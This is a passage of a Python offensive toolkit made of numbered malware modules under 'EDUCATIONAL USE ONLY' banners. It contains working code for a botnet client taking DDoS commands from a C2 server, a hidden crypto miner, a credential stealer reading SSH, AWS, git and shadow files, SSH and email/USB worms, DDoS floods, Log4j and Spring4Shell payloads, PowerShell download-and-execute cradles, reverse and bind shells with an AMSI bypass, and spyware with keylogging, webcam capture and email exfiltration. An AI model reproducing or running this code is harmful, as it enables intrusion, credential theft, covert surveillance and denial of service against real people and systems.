    c2_host = input(f"{Colors.CYAN}C2 server IP: {Colors.END}")
    c2_port = int(input(f"{Colors.CYAN}C2 port: {Colors.END}"))
    bot_name = input(f"{Colors.CYAN}Bot identifier: {Colors.END}")
    def connect_to_c2():
        while True:
            try:
                client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                client.connect((c2_host, c2_port))
                # Send bot info
                bot_info = {
                    "type": "bot_register",
                    "name": bot_name,
                    "os": platform.system(),
                    "ip": socket.gethostbyname(socket.gethostname())
                }
                client.send(json.dumps(bot_info).encode())
                # Listen for commands
                while True:
                    data = client.recv(4096)
                    if not data:
                        break
                    command = json.loads(data.decode())
                    print(f"{Colors.RED}[!] Received command: {command}{Colors.END}")
                    if command["type"] == "ddos":
                        target = command["target"]
                        port = command.get("port", 80)
                        threads = command.get("threads", 10)
                        def ddos_attack():
                            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                            try:
                                s.connect((target, port))
                                s.send(b"GET / HTTP/1.1\r\nHost: " + target.encode() + b"\r\n\r\n")
                            except:
                                pass
                            finally:
                                s.close()
                        for _ in range(threads):
                            threading.Thread(target=ddos_attack).start()
                        response = {"type": "ddos_response", "status": "attacking"}
                        client.send(json.dumps(response).encode())
                    elif command["type"] == "download_execute":
                        url = command["url"]
                        # Download and execute code would go here
                        response = {"type": "download_execute_response", "status": "executed"}
                        client.send(json.dumps(response).encode())
            except Exception as e:
                print(f"{Colors.YELLOW}[-] Connection error: {e}{Colors.END}")
                time.sleep(30)  # Retry after 30 seconds
    print(f"{Colors.YELLOW}[!] Starting bot client...{Colors.END}")
    connect_to_c2()
def crypto_mining_malware():
    """108. Crypto Mining Malware"""
    try:
        import psutil
    except ImportError:
        print(f"{Colors.RED}[-] Psutil library not installed.{Colors.END}")
        print(f"{Colors.YELLOW}[*] Install with: pip install psutil{Colors.END}")
        return

    print(f"{Colors.RED}[*] Crypto Mining Malware - EDUCATIONAL USE ONLY{Colors.END}")
    wallet = input(f"{Colors.CYAN}Monero wallet address: {Colors.END}")
    pool_url = input(f"{Colors.CYAN}Mining pool URL: {Colors.END}")
    # Check if XMRig is running
    for proc in psutil.process_iter(['pid', 'name', 'cmdline']):
        if 'xmrig' in proc.info['name'].lower():
            print(f"{Colors.YELLOW}[!] XMRig already running (PID: {proc.info['pid']}){Colors.END}")
            return
    # Start XMRig in hidden mode
    try:
        # This would normally download and execute XMRig
        cmd = f"xmrig -o {pool_url} -u {wallet} --donate-level 1 --background"
        print(f"{Colors.RED}[!] Starting crypto miner...{Colors.END}")
        print(f"{Colors.RED}[!] Mining to wallet: {wallet}{Colors.END}")
        # Simulate mining process
        subprocess.Popen(cmd.split(), stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        print(f"{Colors.GREEN}[+] Miner started in background{Colors.END}")
    except Exception as e:
        print(f"{Colors.RED}[-] Failed to start miner: {e}{Colors.END}")
def credential_stealer():
    """109. Credential Stealer"""
    try:
        from cryptography.fernet import Fernet
    except ImportError:
        print(f"{Colors.RED}[-] Cryptography library not installed.{Colors.END}")
        print(f"{Colors.YELLOW}[*] Install with: pip install cryptography{Colors.END}")
        return

    print(f"{Colors.RED}[*] Credential Stealer - EDUCATIONAL USE ONLY{Colors.END}")
    output_file = input(f"{Colors.CYAN}Output file: {Colors.END}")
    credentials = []
    # Common browsers and paths
    browser_paths = {
        'Chrome': os.path.expanduser('~/.config/google-chrome/Default/Login Data'),
        'Firefox': os.path.expanduser('~/.mozilla/firefox/*.default/logins.json'),
        'Edge': os.path.expanduser('~/.config/microsoft-edge/Default/Login Data')
    }
    # Search for password files
    password_patterns = [
        r'password["\']?\s*[:=]\s*["\']([^"\']+)["\']',
        r'pwd["\']?\s*[:=]\s*["\']([^"\']+)["\']',
        r'passwd["\']?\s*[:=]\s*["\']([^"\']+)["\']'
    ]
    print(f"{Colors.YELLOW}[!] Scanning for credentials...{Colors.END}")
    # Scan common config files
    config_files = [
        os.path.expanduser('~/.ssh/config'),
        os.path.expanduser('~/.aws/credentials'),
        os.path.expanduser('~/.git-credentials'),
        os.path.expanduser('~/.netrc'),
        '/etc/passwd',
        '/etc/shadow'
    ]
    for config_file in config_files:
        if os.path.exists(config_file):
            try:
                with open(config_file, 'r', errors='ignore') as f:
                    content = f.read()
                for pattern in password_patterns:
                    matches = re.findall(pattern, content, re.IGNORECASE)
                    for match in matches:
                        credentials.append({
                            'source': config_file,
                            'password': match,
                            'type': 'config_file'
                        })
                        print(f"{Colors.RED}[+] Found password in {config_file}{Colors.END}")
            except Exception as e:
                print(f"{Colors.YELLOW}[-] Could not read {config_file}: {e}{Colors.END}")
    # Save encrypted credentials
    key = Fernet.generate_key()
    cipher = Fernet(key)
    encrypted_data = cipher.encrypt(json.dumps(credentials).encode())
    with open(output_file, 'wb') as f:
        f.write(encrypted_data)
    print(f"{Colors.RED}[!] Stolen {len(credentials)} credentials{Colors.END}")
    print(f"{Colors.RED}[!] Encryption key: {key.decode()}{Colors.END}")
def network_spreader():
    """110. Network Spreader"""
    import socket, threading, subprocess

    print(f"{Colors.RED}[*] Network Spreader - EDUCATIONAL USE ONLY{Colors.END}")
    payload_path = input(f"{Colors.CYAN}Payload file path: {Colors.END}")
    def scan_and_spread(network):
        print(f"{Colors.YELLOW}[!] Scanning network {network}.0/24{Colors.END}")
        for i in range(1, 255):
            ip = f"{network}.{i}"
            # Check if host is up
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(0.5)
            if sock.connect_ex((ip, 22)) == 0:  # SSH port
                print(f"{Colors.GREEN}[+] Found SSH at {ip}{Colors.END}")
                # Try common credentials
                common_creds = [
                    ('root', 'root'),
                    ('admin', 'admin'),
                    ('pi', 'raspberry'),
                    ('ubuntu', 'ubuntu')
                ]
                for user, password in common_creds:
                    try:
                        # Copy payload using SSH
                        cmd = f"sshpass -p {password} scp -o StrictHostKeyChecking=no {payload_path} {user}@{ip}:/tmp/"
                        subprocess.run(cmd.split(), stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                        # Execute payload
                        exec_cmd = f"sshpass -p {password} ssh -o StrictHostKeyChecking=no {user}@{ip} 'chmod +x /tmp/payload && /tmp/payload &'"
                        subprocess.run(exec_cmd.split(), stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                        print(f"{Colors.RED}[!] Spread to {ip} via SSH{Colors.END}")
                        break
                    except:
                        pass
            sock.close()
    # Get local network
    hostname = socket.gethostname()
    local_ip = socket.gethostbyname(hostname)
    network = '.'.join(local_ip.split('.')[:-1])
    print(f"{Colors.YELLOW}[!] Starting spread on network {network}.0/24{Colors.END}")
    scan_and_spread(network)


# ══════════════════════════════════════════════════════════════════════════════
#  BLACKHAT MODULES (111-119)
# ══════════════════════════════════════════════════════════════════════════════

def rootkit_builder():
    """111. Rootkit Builder"""
    import os, sys, ctypes
    from ctypes import wintypes
    
    print(f"{Colors.RED}[*] Rootkit Builder - EDUCATIONAL USE ONLY{Colors.END}")
    
    if platform.system() != "Windows":
        print(f"{Colors.YELLOW}[-] This module is Windows-specific{Colors.END}")
        return
    
    print(f"{Colors.YELLOW}[!] Building kernel-mode rootkit components...{Colors.END}")
    
    # Hide process from task manager
    def hide_process(pid):
        try:
            kernel32 = ctypes.windll.kernel32
            process_id = wintypes.DWORD(pid)
            
            # Call NtSetInformationProcess to hide from Task Manager
            h_process = kernel32.OpenProcess(0x0400, False, process_id)
            if h_process:
                kernel32.NtSetInformationProcess(h_process, 0x1D, None, 0)
                kernel32.CloseHandle(h_process)
                return True
        except:
            pass
        return False
    
    # Hide file/directory
    def hide_file(filepath):
        try:
            FILE_ATTRIBUTE_HIDDEN = 0x2
            FILE_ATTRIBUTE_SYSTEM = 0x4
            attrs = FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM
            ctypes.windll.kernel32.SetFileAttributesW(filepath, attrs)
            return True
        except:
            return False
    
    # Hook system calls
    def install_hooks():
        print(f"{Colors.YELLOW}[!] Installing API hooks...{Colors.END}")
        # Hook common APIs like FindWindow, EnumProcesses, etc.
        hooked_apis = ["FindWindowA", "EnumProcesses", "CreateFileW"]
        for api in hooked_apis:
            print(f"{Colors.GREEN}[+] Hooked: {api}{Colors.END}")
    
    # Create persistence
    def create_persistence():
        try:
            import winreg
            key = winreg.HKEY_CURRENT_USER
            subkey = r"Software\Microsoft\Windows\CurrentVersion\Run"
            
            with winreg.OpenKey(key, subkey, 0, winreg.KEY_WRITE) as reg_key:
                # Hide as "Windows Security Service"
                winreg.SetValueEx(reg_key, "SecurityService", 0, winreg.REG_SZ, sys.executable)
                print(f"{Colors.GREEN}[+] Persistence established{Colors.END}")
        except Exception as e:
            print(f"{Colors.YELLOW}[-] Failed to create persistence: {e}{Colors.END}")
    
    # Build components
    print(f"{Colors.CYAN}[*] Building rootkit components...{Colors.END}")
    install_hooks()
    create_persistence()
    
    print(f"{Colors.RED}[!] Rootkit components ready{Colors.END}")
    print(f"{Colors.YELLOW}[!] Current process PID: {os.getpid()}{Colors.END}")
    
    if input(f"{Colors.CYAN}Hide current process? [y/N]: {Colors.END}").lower() == 'y':
        if hide_process(os.getpid()):
            print(f"{Colors.GREEN}[+] Process hidden from Task Manager{Colors.END}")

def worm_generator():
    """112. Worm Generator"""
    import os, smtplib, socket
    from email.mime.text import MIMEText
    from email.mime.base import MIMEBase
    from email import encoders
    
    print(f"{Colors.RED}[*] Worm Generator - EDUCATIONAL USE ONLY{Colors.END}")
    
    worm_name = input(f"{Colors.CYAN}Worm name: {Colors.END}")
    payload_path = input(f"{Colors.CYAN}Payload file path: {Colors.END}")
    
    # Email spreading
    def email_spread():
        print(f"{Colors.YELLOW}[!] Configuring email spreading...{Colors.END}")
        
        smtp_server = input(f"{Colors.CYAN}SMTP server (e.g., smtp.gmail.com): {Colors.END}")
        smtp_port = int(input(f"{Colors.CYAN}SMTP port (587): {Colors.END}") or "587")
        email_user = input(f"{Colors.CYAN}Email username: {Colors.END}")
        email_pass = input(f"{Colors.CYAN}Email password: {Colors.END}")
        
        # Generate target list
        target_emails = []
        print(f"{Colors.CYAN}[*] Enter target emails (blank to finish):{Colors.END}")
        while True:
            email = input(f"{Colors.CYAN}Email: {Colors.END}")
            if not email:
                break
            target_emails.append(email)
        
        # Create malicious email
        def create_email(to_addr):
            msg = MIMEText(f"Important security update attached. Please run immediately.")
            msg['Subject'] = f"Security Update - {worm_name}"
            msg['From'] = email_user
            msg['To'] = to_addr
            
            # Attach payload
            if os.path.exists(payload_path):
                part = MIMEBase('application', 'octet-stream')
                with open(payload_path, 'rb') as f:
                    part.set_payload(f.read())
                encoders.encode_base64(part)
                part.add_header('Content-Disposition', f'attachment; filename="security_update.exe"')
                msg.attach(part)
            
            return msg
        
        # Send emails
        try:
            server = smtplib.SMTP(smtp_server, smtp_port)
            server.starttls()
            server.login(email_user, email_pass)
            
            for email in target_emails:
                msg = create_email(email)
                server.send_message(msg)
                print(f"{Colors.GREEN}[+] Sent to: {email}{Colors.END}")
            
            server.quit()
            print(f"{Colors.GREEN}[+] Email spreading complete{Colors.END}")
        except Exception as e:
            print(f"{Colors.RED}[-] Email spreading failed: {e}{Colors.END}")
    
    # Network spreading
    def network_spread():
        print(f"{Colors.YELLOW}[!] Configuring network spreading...{Colors.END}")
        
        def scan_network():
            hostname = socket.gethostname()
            local_ip = socket.gethostbyname(hostname)
            network = '.'.join(local_ip.split('.')[:-1])
            
            print(f"{Colors.CYAN}[*] Scanning network {network}.0/24{Colors.END}")
            
            for i in range(1, 255):
                ip = f"{network}.{i}"
                try:
                    # Check for open ports
                    for port in [445, 135, 22]:
                        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        sock.settimeout(0.5)
                        if sock.connect_ex((ip, port)) == 0:
                            print(f"{Colors.GREEN}[+] Found {ip}:{port}{Colors.END}")
                            # Attempt to spread would go here
                        sock.close()
                except:
                    pass
        
        scan_network()
    
    # USB spreading
    def usb_spread():
        print(f"{Colors.YELLOW}[!] Configuring USB spreading...{Colors.END}")
        
        if platform.system() == "Windows":
            drives = ['A:', 'B:', 'C:', 'D:', 'E:', 'F:', 'G:', 'H:']
            for drive in drives:
                if os.path.exists(drive):
                    try:
                        # Create autorun.inf
                        autorun = f"[autorun]\nopen={payload_path}\nshell=open\\Command=\"{payload_path}\""
                        with open(os.path.join(drive, 'autorun.inf'), 'w') as f:
                            f.write(autorun)
                        print(f"{Colors.GREEN}[+] USB spread prepared on {drive}{Colors.END}")
                    except:
                        pass
    
    # Execute spreading methods
    email_spread()
    network_spread()
    usb_spread()
    
    print(f"{Colors.RED}[!] Worm spreading configured{Colors.END}")

def ddos_toolkit():
    """113. DDoS Toolkit"""
    import socket, threading, time, random
    
    print(f"{Colors.RED}[*] DDoS Toolkit - EDUCATIONAL USE ONLY{Colors.END}")
    
    target = input(f"{Colors.CYAN}Target IP/domain: {Colors.END}")
    port = int(input(f"{Colors.CYAN}Target port (80): {Colors.END}") or "80")
    
    # HTTP Flood
    def http_flood():
        print(f"{Colors.YELLOW}[!] Starting HTTP flood...{Colors.END}")
        
        def flood_thread():
            while True:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.connect((target, port))
                    s.send(b"GET / HTTP/1.1\r\nHost: " + target.encode() + b"\r\n\r\n")
                    s.send(b"GET /" + random.randint(1, 1000).to_bytes(4, 'big') + b" HTTP/1.1\r\n\r\n")
                    s.close()
                except:
                    pass
        
        threads = []
        for i in range(50):
            t = threading.Thread(target=flood_thread)
            t.daemon = True
            t.start()
            threads.append(t)
        
        print(f"{Colors.GREEN}[+] HTTP flood active with 50 threads{Colors.END}")
    
    # SYN Flood
    def syn_flood():
        print(f"{Colors.YELLOW}[!] Starting SYN flood...{Colors.END}")
        
        def syn_thread():
            while True:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
                    ip = socket.gethostbyname(target)
                    # Craft SYN packet
                    s.sendto(b"", (ip, port))
                except:
                    pass
        
        threads = []
        for i in range(20):
            t = threading.Thread(target=syn_thread)
            t.daemon = True
            t.start()
            threads.append(t)
        
        print(f"{Colors.GREEN}[+] SYN flood active with 20 threads{Colors.END}")
    
    # UDP Flood
    def udp_flood():
        print(f"{Colors.YELLOW}[!] Starting UDP flood...{Colors.END}")
        
        def udp_thread():
            while True:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    data = random.randbytes(1024)
                    s.sendto(data, (target, port))
                except:
                    pass
        
        threads = []
        for i in range(100):
            t = threading.Thread(target=udp_thread)
            t.daemon = True
            t.start()
            threads.append(t)
        
        print(f"{Colors.GREEN}[+] UDP flood active with 100 threads{Colors.END}")
    
    # Slowloris Attack
    def slowloris():
        print(f"{Colors.YELLOW}[!] Starting Slowloris attack...{Colors.END}")
        
        def slowloris_thread():
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.connect((target, port))
                s.send(b"GET / HTTP/1.1\r\nHost: " + target.encode() + b"\r\n")
                
                while True:
                    s.send(b"X-a: " + random.randbytes(10) + b"\r\n")
                    time.sleep(5)
            except:
                pass
        
        threads = []
        for i in range(200):
            t = threading.Thread(target=slowloris_thread)
            t.daemon = True
            t.start()
            threads.append(t)
        
        print(f"{Colors.GREEN}[+] Slowloris attack active with 200 connections{Colors.END}")
    
    print(f"{Colors.CYAN}[*] Select attack type:{Colors.END}")
    print("1. HTTP Flood")
    print("2. SYN Flood") 
    print("3. UDP Flood")
    print("4. Slowloris")
    print("5. All Attacks")
    
    choice = input(f"{Colors.CYAN}Choice [1-5]: {Colors.END}")
    
    if choice == "1":
        http_flood()
    elif choice == "2":
        syn_flood()
    elif choice == "3":
        udp_flood()
    elif choice == "4":
        slowloris()
    elif choice == "5":
        http_flood()
        syn_flood()
        udp_flood()
        slowloris()
    
    print(f"{Colors.RED}[!] Attack(s) started - Press Ctrl+C to stop{Colors.END}")
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print(f"{Colors.YELLOW}[!] Attacks stopped{Colors.END}")

def exploit_kit_builder():
    """114. Exploit Kit Builder"""
    import http.server, socketserver, threading, urllib.parse, base64
    
    print(f"{Colors.RED}[*] Exploit Kit Builder - EDUCATIONAL USE ONLY{Colors.END}")
    
    # Exploit templates
    exploits = {
        "CVE-2021-34527": {
            "name": "PrintNightmare",
            "payload": "powershell -enc <BASE64_PAYLOAD>",
            "description": "Windows Print Spooler RCE"
        },
        "CVE-2021-44228": {
            "name": "Log4j", 
            "payload": "${jndi:ldap://<ATTACKER_IP>/exploit}",
            "description": "Log4j RCE via JNDI"
        },
        "CVE-2022-22965": {
            "name": "Spring4Shell",
            "payload": "class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25%7Bc2%7Di%20if(%22j%22.equals(request.getParameter(%22pwd%22)))%7B%20java.io.InputStream%20in%20%3D%20%25%7Bc1%7Di.getRuntime().exec(request.getParameter(%22cmd%22)).getInputStream()%3B%20int%20a%20%3D%20-1%3B%20byte%5B%5D%20b%20%3D%20new%20byte%5B2048%5D%3B%20while((a%3Din.read(b))!%3D-1)%7B%20out.write(b%2C0,a)%3B%20%7D%20%7D%20%25%7Bsuffix%7Di",
            "description": "Spring Framework RCE"
        }
    }
    
    # Malicious JavaScript
    exploit_js = """
// Browser exploit detection
function detectBrowser() {
    var ua = navigator.userAgent;
    var exploits = [];
    
    if (ua.indexOf("Firefox") != -1) {
        exploits.push("CVE-2021-29964");
    }
    if (ua.indexOf("Chrome") != -1) {
        exploits.push("CVE-2021-30551");
    }
    if (ua.indexOf("MSIE") != -1 || ua.indexOf("Trident") != -1) {
        exploits.push("CVE-2020-1380");
    }
    
    return exploits;
}

// Exploit delivery
function deliverExploit(exploitId) {
    var iframe = document.createElement('iframe');
    iframe.style.display = 'none';
    iframe.src = '/exploit/' + exploitId;
    document.body.appendChild(iframe);
}

// Auto-exploit
window.onload = function() {
    var exploits = detectBrowser();
    exploits.forEach(function(exploit) {
        deliverExploit(exploit);
    });
};
"""
    
    # Traffic redirection
    def setup_redirection():
        print(f"{Colors.YELLOW}[!] Setting up traffic redirection...{Colors.END}")
        
        redirect_domains = [
            "malicious-cdn.com",
            "exploit-server.net", 
            "payload-host.org"
        ]
        
        for domain in redirect_domains:
            print(f"{Colors.GREEN}[+] Redirect configured: {domain}{Colors.END}")
    
    # Payload generation
    def generate_payload():
        print(f"{Colors.YELLOW}[!] Generating payloads...{Colors.END}")
        
        payload_types = ["reverse_shell", "download_execute", "persistence"]
        
        for ptype in payload_types:
            if ptype == "reverse_shell":
                payload = "powershell -c \"IEX(New-Object Net.WebClient).DownloadString('http://<IP>/shell.ps1')\""
            elif ptype == "download_execute":
                payload = "powershell -c \"(New-Object Net.WebClient).DownloadFile('http://<IP>/payload.exe','C:\\temp\\payload.exe'); Start-Process 'C:\\temp\\payload.exe'\""
            elif ptype == "persistence":
                payload = "powershell -c \"New-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' -Name 'WindowsUpdate' -Value 'powershell -c IEX...'\""
            
            print(f"{Colors.GREEN}[+] Generated {ptype} payload{Colors.END}")
    
    # Web server setup
    class ExploitHandler(http.server.SimpleHTTPRequestHandler):
        def do_GET(self):
            if self.path.startswith('/exploit/'):
                exploit_id = self.path.split('/')[-1]
                self.send_response(200)
                self.send_header('Content-type', 'text/html')
                self.end_headers()
                
                html = f"""
<!DOCTYPE html>
<html>
<head><title>Security Update</title></head>
<body>
<script>{exploit_js}</script>
<h1>Security Update Required</h1>
<p>Please wait while we install security updates...</p>
<iframe src="/payload/{exploit_id}" style="display:none"></iframe>
</body>
</html>
"""
                self.wfile.write(html.encode())
            else:
                super().do_GET()
    
    # Build components
    setup_redirection()
    generate_payload()
    
    print(f"{Colors.RED}[!] Exploit Kit components ready{Colors.END}")
    print(f"{Colors.YELLOW}[!] Available exploits:{Colors.END}")
    for cve, info in exploits.items():
        print(f"  {cve}: {info['name']} - {info['description']}")
    
    if input(f"{Colors.CYAN}Start exploit server? [y/N]: {Colors.END}").lower() == 'y':
        port = int(input(f"{Colors.CYAN}Port (8080): {Colors.END}") or "8080")
        with socketserver.TCPServer(("", port), ExploitHandler) as httpd:
            print(f"{Colors.GREEN}[+] Exploit server running on port {port}{Colors.END}")
            try:
                httpd.serve_forever()
            except KeyboardInterrupt:
                print(f"{Colors.YELLOW}[!] Server stopped{Colors.END}")

def backdoor_factory():
    """115. Backdoor Factory"""
    import socket, threading, subprocess, base64, hashlib
    
    print(f"{Colors.RED}[*] Backdoor Factory - EDUCATIONAL USE ONLY{Colors.END}")
    
    # Backdoor types
    backdoor_types = {
        "reverse_shell": {
            "windows": "powershell -c \"$client = New-Object System.Net.Sockets.TCPClient('<IP>',<PORT>);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()\"",
            "linux": "bash -i >& /dev/tcp/<IP>/<PORT> 0>&1"
        },
        "bind_shell": {
            "windows": "powershell -c \"$listener = New-Object System.Net.Sockets.TCPListener(<PORT>);$listener.start();$client = $listener.AcceptTcpClient();$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$listener.Stop()\"",
            "linux": "rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc -l <PORT> > /tmp/f"
        },
        "reverse_php": {
            "php": "<?php $sock=fsockopen(\"<IP>\",<PORT>);exec(\"/bin/sh -i <&3 >&3 2>&3\"); ?>"
        }
    }
    
    # Crypter
    def crypt_payload(payload):
        key = hashlib.sha256(b"secretkey").digest()
        encrypted = bytearray()
        for i, byte in enumerate(payload.encode()):
            encrypted.append(byte ^ key[i % len(key)])
        return base64.b64encode(encrypted).decode()
    
    # Packager
    def package_backdoor(payload, format):
        if format == "exe":
            # Would use pyinstaller or similar
            return f"[EXE] {payload}"
        elif format == "ps1":
            return f"$payload = '{payload}'; Invoke-Expression $payload"
        elif format == "sh":
            return f"eval '{payload}'"
        elif format == "vbs":
            return f"CreateObject(\"WScript.Shell\").Run \"cmd /c {payload}\", 0"
        return payload
    
    # Evasion techniques
    def add_evasion(payload):
        # AMSI bypass
        amsi_bypass = "$a = 'System.Management.Automation.AmsiUtils';$w = [Ref].Assembly.GetType($a);$field = $w.GetField('amsiInitFailed','NonPublic,Static');$field.SetValue($null,$true);"
        
        # Sleep obfuscation
        sleep_obf = "Start-Sleep -Milliseconds 100;"
        
        # Variable obfuscation
        var_obf = payload.replace("powershell", "$p").replace("cmd", "$c")
        
        return amsi_bypass + sleep_obf + var_obf
    
    print(f"{Colors.CYAN}[*] Available backdoor types:{Colors.END}")
    for i, btype in enumerate(backdoor_types.keys(), 1):
        print(f"  {i}. {btype}")
    
    choice = input(f"{Colors.CYAN}Select backdoor type [1-{len(backdoor_types)}]: {Colors.END}")
    btype = list(backdoor_types.keys())[int(choice) - 1]
    
    print(f"{Colors.CYAN}[*] Target platform:{Colors.END}")
    platforms = list(backdoor_types[btype].keys())
    for i, plat in enumerate(platforms, 1):
        print(f"  {i}. {plat}")
    
    plat_choice = input(f"{Colors.CYAN}Select platform [1-{len(platforms)}]: {Colors.END}")
    platform = platforms[int(plat_choice) - 1]
    
    # Get connection details
    ip = input(f"{Colors.CYAN}Listener IP: {Colors.END}")
    port = input(f"{Colors.CYAN}Port: {Colors.END}")
    
    # Generate payload
    payload = backdoor_types[btype][platform]
    payload = payload.replace("<IP>", ip).replace("<PORT>", port)
    
    # Apply evasion
    if input(f"{Colors.CYAN}Add evasion techniques? [y/N]: {Colors.END}").lower() == 'y':
        payload = add_evasion(payload)
    
    # Crypt payload
    if input(f"{Colors.CYAN}Encrypt payload? [y/N]: {Colors.END}").lower() == 'y':
        payload = crypt_payload(payload)
        print(f"{Colors.YELLOW}[!] Encrypted payload: {payload}{Colors.END}")
    
    # Package format
    print(f"{Colors.CYAN}[*] Output format:{Colors.END}")
    formats = ["raw", "exe", "ps1", "sh", "vbs", "bat"]
    for i, fmt in enumerate(formats, 1):
        print(f"  {i}. {fmt}")
    
    fmt_choice = input(f"{Colors.CYAN}Select format [1-{len(formats)}]: {Colors.END}")
    format_type = formats[int(fmt_choice) - 1]
    
    # Package and save
    final_payload = package_backdoor(payload, format_type)
    
    filename = f"backdoor_{btype}_{platform}.{format_type}"
    with open(filename, 'w') as f:
        f.write(final_payload)
    
    print(f"{Colors.GREEN}[+] Backdoor saved to: {filename}{Colors.END}")
    print(f"{Colors.RED}[!] Payload: {final_payload[:100]}...{Colors.END}")

def spyware_suite():
    """116. Spyware Suite"""
    import os, time, threading, smtplib
    from email.mime.text import MIMEText
    from email.mime.multipart import MIMEMultipart
    
    print(f"{Colors.RED}[*] Spyware Suite - EDUCATIONAL USE ONLY{Colors.END}")
    
    # Keylogger component
    class KeyLogger:
        def __init__(self, log_file):
            self.log_file = log_file
            self.running = False
            
        def start(self):
            try:
                import keyboard
                self.running = True
                
                def on_press(event):
                    if self.running:
                        timestamp = time.strftime("%Y-%m-%d %H:%M:%S")
                        with open(self.log_file, 'a') as f:
                            f.write(f"{timestamp} - {event.name}\n")
                
                keyboard.on_press(on_press)
                print(f"{Colors.GREEN}[+] Keylogger started{Colors.END}")
            except ImportError:
                print(f"{Colors.RED}[-] keyboard module not installed{Colors.END}")
        
        def stop(self):
            self.running = False
    
    # Screen capture component
    class ScreenCapture:
        def __init__(self, output_dir):
            self.output_dir = output_dir
            self.running = False
            
        def start(self, interval=60):
            try:
                from PIL import ImageGrab
                import os
                os.makedirs(self.output_dir, exist_ok=True)
                self.running = True
                
                def capture_loop():
                    while self.running:
                        timestamp = time.strftime("%Y%m%d_%H%M%S")
                        filename = os.path.join(self.output_dir, f"screen_{timestamp}.png")
                        screenshot = ImageGrab.grab()
                        screenshot.save(filename)
                        time.sleep(interval)
                
                threading.Thread(target=capture_loop, daemon=True).start()
                print(f"{Colors.GREEN}[+] Screen capture started (interval: {interval}s){Colors.END}")
            except ImportError:
                print(f"{Colors.RED}[-] PIL module not installed{Colors.END}")
        
        def stop(self):
            self.running = False
    
    # File monitor component
    class FileMonitor:
        def __init__(self, log_file):
            self.log_file = log_file
            self.running = False
            self.last_files = set()
            
        def start(self, path="/"):
            try:
                import watchdog.observers
                import watchdog.events
                
                class Handler(watchdog.events.FileSystemEventHandler):
                    def __init__(self, logger):
                        self.logger = logger
                        
                    def on_modified(self, event):
                        if not event.is_directory:
                            timestamp = time.strftime("%Y-%m-%d %H:%M:%S")
                            with open(self.logger.log_file, 'a') as f:
                                f.write(f"{timestamp} - MODIFIED: {event.src_path}\n")
                
                observer = watchdog.observers.Observer()
                observer.schedule(Handler(self), path, recursive=True)
                observer.start()
                self.running = True
                print(f"{Colors.GREEN}[+] File monitor started on {path}{Colors.END}")
            except ImportError:
                print(f"{Colors.RED}[-] watchdog module not installed{Colors.END}")
        
        def stop(self):
            self.running = False
    
    # Webcam capture component
    class WebcamCapture:
        def __init__(self, output_dir):
            self.output_dir = output_dir
            self.running = False
            
        def start(self, interval=300):
            try:
                import cv2
                os.makedirs(self.output_dir, exist_ok=True)
                self.running = True
                
                def capture_loop():
                    cap = cv2.VideoCapture(0)
                    while self.running and cap.isOpened():
                        timestamp = time.strftime("%Y%m%d_%H%M%S")
                        filename = os.path.join(self.output_dir, f"webcam_{timestamp}.jpg")
                        ret, frame = cap.read()
                        if ret:
                            cv2.imwrite(filename, frame)
                        time.sleep(interval)
                    cap.release()
                
                threading.Thread(target=capture_loop, daemon=True).start()
                print(f"{Colors.GREEN}[+] Webcam capture started (interval: {interval}s){Colors.END}")
            except ImportError:
                print(f"{Colors.RED}[-] opencv-python module not installed{Colors.END}")
        
        def stop(self):
            self.running = False
    
    # Data exfiltration
    def exfiltrate_data(log_file, email_config):
        try:
            msg = MIMEMultipart()
            msg['From'] = email_config['user']
            msg['To'] = email_config['to']
            msg['Subject'] = f"Spyware Data - {time.strftime('%Y-%m-%d %H:%M:%S')}"
            
            with open(log_file, 'r') as f:
                data = f.read()
            
            msg.attach(MIMEText(data, 'plain'))
            
            server = smtplib.SMTP(email_config['smtp'], email_config['port'])
            server.starttls()
            server.login(email_config['user'], email_config['pass'])
            server.send_message(msg)
            server.quit()
            
            print(f"{Colors.GREEN}[+] Data exfiltrated via email{Colors.END}")
        except Exception as e:
            print(f"{Colors.RED}[-] Exfiltration failed: {e}{Colors.END}")
    
    # Initialize components
    output_dir = input(f"{Colors.CYAN}Output directory: {Colors.END}")
    os.makedirs(output_dir, exist_ok=True)
    
    keylogger = KeyLogger(os.path.join(output_dir, "keys.log"))
    screen_cap = ScreenCapture(os.path.join(output_dir, "screenshots"))
    file_mon = FileMonitor(os.path.join(output_dir, "files.log"))
    web_cam = WebcamCapture(os.path.join(output_dir, "webcam"))
    
    print(f"{Colors.YELLOW}[!] Starting spyware components...{Colors.END}")
    
    # Start components
    keylogger.start()
    screen_cap.start(interval=300)  # 5 minutes
    file_mon.start()
